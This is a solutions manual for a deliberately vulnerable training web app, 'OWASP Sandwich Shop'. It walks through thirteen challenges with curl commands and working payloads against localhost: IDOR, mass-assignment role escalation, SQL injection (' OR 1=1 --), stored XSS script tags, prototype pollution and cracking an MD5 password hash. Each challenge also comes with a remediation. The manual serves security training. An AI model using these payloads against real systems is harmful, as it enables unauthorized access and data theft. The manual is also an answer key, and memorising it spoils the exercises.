# 📖 OWASP Sandwich Shop - Solutions Manual

> ⚠️ **SPOILER ALERT:** This document contains technical walkthroughs and remediation strategies for all challenges in the **OWASP Sandwich Shop**. Use this guide for training, grading, and defensive reference.

---

## 1. Bite Off More Than You Can Chew (IDOR)
- **OWASP Category:** `A01:2025 - Broken Access Control`
- **Solution:**
  1. Log in as a customer:
     ```bash
     curl -X POST http://localhost:3000/api/auth/login \
       -H "Content-Type: application/json" \
       -d '{"email":"jimmy@sandwich.shop","password":"sandwichlover"}'
     ```
  2. Take the returned JWT token and request order `#1` (belonging to admin):
     ```bash
     curl http://localhost:3000/api/orders/1 \
       -H "Authorization: Bearer <TOKEN>"
     ```
  3. The server returns the admin's secret order data, solving the challenge.
- **Remediation:**
  Enforce authorization checks in the controller:
  ```js
  if (order.userId !== req.user.id && req.user.role !== 'admin') {
    return res.status(403).json({ error: 'Access denied' });
  }
  ```

---

## 2. The Breadwinner (Privilege Escalation)
- **OWASP Category:** `A01:2025 - Broken Access Control`
- **Solution:**
  Send a `PUT` request to `/api/users/profile` with `role: "admin"`:
  ```bash
  curl -X PUT http://localhost:3000/api/users/profile \
    -H "Authorization: Bearer <TOKEN>" \
    -H "Content-Type: application/json" \
    -d '{"role":"admin"}'
  ```
- **Remediation:**
  Use strict property allowlisting (or DTOs) instead of blindly updating parameters:
  ```js
  const allowed = { name: req.body.name, address: req.body.address };
  ```

---

## 3. Recipe Leak (Exposed Backup)
- **OWASP Category:** `A02:2025 - Security Misconfiguration`
- **Solution:**
  Fetch the exposed database backup:
  ```bash
  curl -O http://localhost:3000/backups/sandwich-shop.db.bak
  ```
- **Remediation:**
  Store backups outside the public web server document root and restrict access with IAM policies.

---

## 4. Spilled Mayo (Verbose Debug Disclosure)
- **OWASP Category:** `A02:2025 - Security Misconfiguration`
- **Solution:**
  Send a request to the debug endpoint:
  ```bash
  curl http://localhost:3000/api/debug/env
  ```
- **Remediation:**
  Disable debug endpoints in production (`NODE_ENV=production`) and never return internal stack traces to end users.

---

## 5. Stale Slices (Supply Chain Failures)
- **OWASP Category:** `A03:2025 - Software Supply Chain Failures`
- **Solution:**
  Inspect `package.json` or run `npm audit` to identify outdated or vulnerable dependencies.
- **Remediation:**
  Automate dependency scanning with Dependabot or Snyk and lock dependency hashes in `package-lock.json`.

---

## 6. Plain Rye (Weak Cryptography)
- **OWASP Category:** `A04:2025 - Cryptographic Failures`
- **Solution:**
  Lookup the admin's MD5 hash `0192023a7bbd73250516f069df18b500` in a rainbow table (e.g. crackstation.net) -> `admin123`.
  Log in using `admin@sandwich.shop` / `admin123`.
- **Remediation:**
  Use modern salted password hashing algorithms such as Argon2id or bcrypt (cost factor >= 12).

---

## 7. Order By 1=1 (SQL Injection)
- **OWASP Category:** `A05:2025 - Injection`
- **Solution:**
  Navigate to the search bar and input:
  `' OR 1=1 --`
  Or via cURL:
  ```bash
  curl "http://localhost:3000/api/sandwiches/search?q=%27%20OR%201%3D1%20--"
  ```
- **Remediation:**
  Use parameterized SQL queries:
  ```js
  db.prepare("SELECT * FROM sandwiches WHERE isVip = 0 AND name LIKE ?").all(`%${q}%`);
  ```

---

## 8. Extra Spicy Script (Stored XSS)
- **OWASP Category:** `A05:2025 - Injection`
- **Solution:**
  Submit a review containing:
  ```html
  <script>alert('XSS')</script>
  ```
  Or:
  ```html
  <img src=x onerror=alert('XSS')>
  ```
- **Remediation:**
  Sanitize user HTML inputs on the server using DOMPurify, and render content via `textContent` rather than `innerHTML`. Set a strict Content Security Policy (`CSP`).

---

## 9. Negative Calorie Sub (Insecure Design)
- **OWASP Category:** `A06:2025 - Insecure Design`
- **Solution:**
  Submit an order with negative quantities or coupon `FREESUB2025`:
  ```bash
  curl -X POST http://localhost:3000/api/orders \
    -H "Authorization: Bearer <TOKEN>" \
    -H "Content-Type: application/json" \
    -d '{"items":[{"sandwichId":1,"quantity":-5}]}'
  ```
- **Remediation:**
  Validate inputs strictly with schema validation (e.g., Zod):
  `quantity must be an integer >= 1`.

---

## 10. Sub-Standard Login (Authentication Failures)
- **OWASP Category:** `A07:2025 - Authentication Failures`
- **Solution:**
  Send 5 rapid incorrect passwords to `/api/auth/login`.
- **Remediation:**
  Implement IP-based and account-based rate limiting using libraries such as `express-rate-limit` and introduce exponential backoff or CAPTCHAs.

---

## 11. Polluted Panini (Prototype Pollution)
- **OWASP Category:** `A08:2025 - Software or Data Integrity Failures`
- **Solution:**
  Import custom recipe:
  ```bash
  curl -X POST http://localhost:3000/api/sandwiches/import-recipe \
    -H "Content-Type: application/json" \
    -d '{"__proto__":{"polluted":true}}'
  ```
- **Remediation:**
  Use `Object.create(null)` for map dictionaries or block sensitive keys (`__proto__`, `constructor`, `prototype`).

---

## 12. Receipt on the Counter (Logging Failures)
- **OWASP Category:** `A09:2025 - Security Logging and Alerting Failures`
- **Solution:**
  Access the server logs:
  ```bash
  curl http://localhost:3000/logs/app.log
  ```
- **Remediation:**
  Mask sensitive fields (PII, passwords, payment info) prior to logging and restrict read access to audit logs.

---

## 13. Fail-Open Feast (Mishandling Exceptions)
- **OWASP Category:** `A10:2025 - Mishandling of Exceptional Conditions`
- **Solution:**
  Order sandwich ID 9 with an invalid non-string `vipToken`:
  ```bash
  curl -X POST http://localhost:3000/api/orders \
    -H "Authorization: Bearer <TOKEN>" \
    -H "Content-Type: application/json" \
    -d '{"items":[{"sandwichId":9,"quantity":1}],"vipToken":{"invalid":true}}'
  ```
- **Remediation:**
  Always design authorization and payment checks to **fail closed**:
  ```js
  try {
    vipApproved = validateVipAccess(token);
  } catch (err) {
    logger.error('VIP validation failed', err);
    vipApproved = false; // Always fail secure!
  }
  ```
